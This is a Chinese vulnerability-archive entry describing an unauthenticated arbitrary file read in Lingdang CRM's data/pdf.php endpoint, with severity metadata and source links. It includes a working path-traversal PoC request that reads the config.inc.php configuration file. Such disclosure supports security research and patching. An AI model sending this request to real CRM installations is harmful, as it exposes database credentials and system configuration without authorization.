---
title: 灵当CRM /pdf.php 文件读取漏洞
cve: ''
severity: 中危
type: 文件读取
vendor: 灵当
product: 灵当CRM
published: '2024-10-18'
poc: Public
language: http
source: https://gobysec.net/updates#Spiritual-CRM-SE
biupoc_url: https://poc.biu.life/ti/YCT2_LZzdMkBY7Vay_V-gkDRfDPpWQvwjj5WvwP8Zd-XtH2uPT2nj43JbMIshilhJeSAEB2KmrgnMjSkEo3kUA
references: []
---

# 灵当CRM /pdf.php 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YCT2_LZzdMkBY7Vay_V-gkDRfDPpWQvwjj5WvwP8Zd-XtH2uPT2nj43JbMIshilhJeSAEB2KmrgnMjSkEo3kUA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：文件读取
- **影响产品**：灵当CRM
- **收录日期**：2024-10-18
- **PoC 状态**：Public

## 描述

灵当CRM是一款专为中小企业打造的智能客户关系管理工具，由上海灵当信息科技有限公司开发并运营。广泛应用于金融、教育、医疗、IT服务、房地产等多个行业领域，帮助企业实现客户个性化管理需求，提升企业竞争力。无论是新客户开拓、老客户维护，还是销售过程管理、服务管理等方面，灵当CRM都能提供全面、高效的解决方案。灵当CRM data/pdf.php 接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。

## PoC

```http
GET /crm/data/pdf.php?url=../config.inc.php HTTP/1.1
Host:
```

独立文件：[`pocs/2024/2024_灵当crm-pdf-php-文件读取漏洞.http`](../../pocs/2024/2024_灵当crm-pdf-php-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Spiritual-CRM-SE
- 无
